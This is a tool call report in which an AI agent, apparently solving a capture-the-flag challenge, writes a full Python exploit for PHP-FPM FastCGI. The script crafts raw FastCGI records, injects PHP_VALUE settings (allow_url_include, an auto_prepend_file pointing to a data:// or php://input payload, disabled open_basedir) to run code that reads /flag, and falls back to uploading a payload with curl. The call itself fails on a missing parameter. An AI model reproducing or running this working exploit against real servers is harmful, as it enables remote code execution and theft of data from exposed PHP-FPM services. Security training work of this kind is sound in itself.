# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-5
- **Identifier**: write_fcgi_data_prepend_exploi
- **Call ID**: 3JWgO4fqPyf0BCbEKCbLz6m34LW

## Parameters

Parameter generation took **28.98s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "bash",
  "identifier": "write_fcgi_data_prepend_exploit",
  "params": {
    "timeout": 5
  }
}
```

<|TOOL_PARAM_content_R2uwx|>
#!/usr/bin/env python3
"""
PHP-FPM FastCGI RCE via data:// auto_prepend_file.
No file on disk needed - injects PHP code directly via stream wrapper.
"""
import socket, struct, time, base64, subprocess, json, sys

HOST = "172.18.0.2"
PORT = 9000

def encode_param(name, value):
    name = name.encode() if isinstance(name, str) else name
    value = value.encode() if isinstance(value, str) else value
    nl, vl = len(name), len(value)
    if nl < 256 and vl < 256:
        return struct.pack("!BB", nl, vl) + name + value
    return struct.pack("!II", nl | 0x80000000, vl | 0x80000000) + name + value

def build_params(env):
    data = b""
    for k, v in env.items():
        data += encode_param(k, v)
    data += b"\x00\x00\x00\x00"
    return data

def fcgi_record(rec_type, req_id, content):
    length = len(content)
    padding = (8 - length % 8) % 8
    header = struct.pack("!BBHHBB", 1, rec_type, req_id, length, padding, 0)
    return header + content + b"\x00" * padding

def recv_response(sock):
    stdout_data = b""
    stderr_data = b""
    while True:
        try:
            hdr = b""
            while len(hdr) < 8:
                c = sock.recv(8 - len(hdr))
                if not c:
                    return stdout_data, stderr_data
                hdr += c
            rtype = hdr[1]
            clen = struct.unpack("!H", hdr[4:6])[0]
            padlen = hdr[6]
            body = b""
            while len(body) < clen + padlen:
                c = sock.recv(clen + padlen - len(body))
                if not c:
                    break
                body += c
            actual = body[:clen]
            if rtype == 6:
                stdout_data += actual
            elif rtype == 7:
                stderr_data += actual
            elif rtype == 3:
                break
        except socket.timeout:
            break
        except Exception as e:
            break
    return stdout_data, stderr_data

def exploit(label, script_filename, php_value, stdin_data=b""):
    print(f"\n{'='*60}")
    print(f"[{label}]")
    print(f"{'='*60}")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(8)
        s.connect((HOST, PORT))
    except Exception as e:
        print(f"  Connect failed: {e}")
        return

    req_id = 1
    begin_body = struct.pack("!HB", 1, 0) + b"\x00" * 5

    params = {
        "GATEWAY_INTERFACE": "CGI/1.1",
        "SERVER_SOFTWARE": "nginx",
        "REMOTE_ADDR": "127.0.0.1",
        "SERVER_ADDR": "127.0.0.1",
        "SERVER_PORT": "80",
        "SERVER_NAME": "localhost",
        "SERVER_PROTOCOL": "HTTP/1.1",
        "REQUEST_METHOD": "GET",
        "QUERY_STRING": "",
        "DOCUMENT_ROOT": "/var/www/html",
        "SCRIPT_FILENAME": script_filename,
        "SCRIPT_NAME": "/index.php",
        "CONTENT_LENGTH": "",
        "CONTENT_TYPE": "",
    }
    if php_value:
        params["PHP_VALUE"] = php_value

    params_data = build_params(params)
    msg = fcgi_record(1, req_id, begin_body)
    msg += fcgi_record(4, req_id, params_data)
    msg += fcgi_record(4, req_id, b"")
    if stdin_data:
        msg += fcgi_record(5, req_id, stdin_data)
    msg += fcgi_record(5, req_id, b"")

    s.sendall(msg)
    time.sleep(2)
    stdout, stderr = recv_response(s)

    text = stdout.decode("utf-8", errors="replace")
    body = text
    if "\r\n\r\n" in text:
        body = text.split("\r\n\r\n", 1)[1]
    elif "\n\n" in text:
        body = text.split("\n\n", 1)[1]

    print(f"  STDOUT({len(stdout)}B): {body[:3000]}")
    if stderr:
        print(f"  STDERR: {stderr.decode('utf-8',errors='replace')[:500]}")
    s.close()
    return body

# PHP code to execute
php_code = '<?php readfile("/flag"); ?>'
b64_code = base64.b64encode(php_code.encode()).decode()

# Step 0: Reset leaked auto_prepend_file from previous tests
print("=== Step 0: Reset PHP-FPM worker state ===")
exploit("reset-prepend", "/var/www/html/index.php",
    "auto_prepend_file=\ndisable_functions=none\nopen_basedir=")

# Step 1: Try data:// auto_prepend_file (no disk file needed)
print("\n=== Step 1: data:// auto_prepend_file ===")
php_value_data = (
    f"allow_url_include=On\n"
    f"auto_prepend_file=data://text/plain;base64,{b64_code}\n"
    f"disable_functions=none\n"
    f"open_basedir="
)
result = exploit("data-prepend", "/var/www/html/index.php", php_value_data)

# Check if flag found
if result and ("flag{" in result.lower() or "FLAG" in result):
    print("\n*** FLAG FOUND! ***")
    sys.exit(0)

# Step 2: Try php://input via STDIN (fix previous ordering issue)
print("\n=== Step 2: php://input via STDIN ===")
php_value_input = (
    "allow_url_include=On\n"
    "auto_prepend_file=php://input\n"
    "disable_functions=none\n"
    "open_basedir="
)
stdin_php = b'<?php readfile("/flag"); ?>'
result = exploit("php-input-stdin", "/var/www/html/index.php", php_value_input, stdin_php)

if result and ("flag{" in result.lower() or "FLAG" in result):
    print("\n*** FLAG FOUND! ***")
    sys.exit(0)

# Step 3: Try without auto_prepend, just PHP_VALUE to override and use include via QUERY_STRING trick
print("\n=== Step 3: Alternative paths ===")

# Try known PHP files that might exist on skumodel
known_scripts = [
    "/var/www/html/index.php",
    "/var/www/html/public/index.php", 
    "/var/www/html/sku_process.php",
    "/var/www/html/process.php",
    "/app/index.php",
]

for script in known_scripts:
    php_value_alt = (
        f"allow_url_include=On\n"
        f"auto_prepend_file=data://text/plain;base64,{b64_code}\n"
        f"disable_functions=none\n"
        f"open_basedir="
    )
    result = exploit(f"try-{script.split('/')[-1]}", script, php_value_alt)
    if result and ("flag{" in result.lower() or "FLAG" in result):
        print("\n*** FLAG FOUND! ***")
        sys.exit(0)
    time.sleep(0.5)

# Step 4: Upload fresh PHP file and use it (reset first should fix upload)
print("\n=== Step 4: Re-upload and use file ===")
try:
    r = subprocess.run(
        ["curl", "-s", "-X", "POST", "http://172.18.0.2:4455/sku_process", 
         "-d", f"data={b64_code}"],
        capture_output=True, text=True, timeout=5
    )
    print(f"  Upload: {r.stdout[:200]}")
    resp = json.loads(r.stdout)
    uploaded_path = resp.get("file_path", "")
    print(f"  Path: {uploaded_path}")
    
    if uploaded_path:
        php_value_file = (
            f"auto_prepend_file={uploaded_path}\n"
            f"disable_functions=none\n"
            f"open_basedir="
        )
        result = exploit("file-prepend", "/var/www/html/index.php", php_value_file)
        if result and ("flag{" in result.lower() or "FLAG" in result):
            print("\n*** FLAG FOUND! ***")
except Exception as e:
    print(f"  Upload attempt failed: {e}")

print("\n=== Done ===")
<|TOOL_PARAM_content_END_R2uwx|>
``````````

### Parsed Parameters (YAML)

``````````yaml
runtime_id: f95abc4d-48d8-448b-95e4-07c6890a834b
shell: ""
timeout: 5
``````````

## Execution Result

``````````
Tool: bash
Status: Failed
Error: error invoking tool[bash]: 参数验证失败: [- at '': missing property 'command']
``````````

## STDOUT

(empty)

## STDERR

(empty)
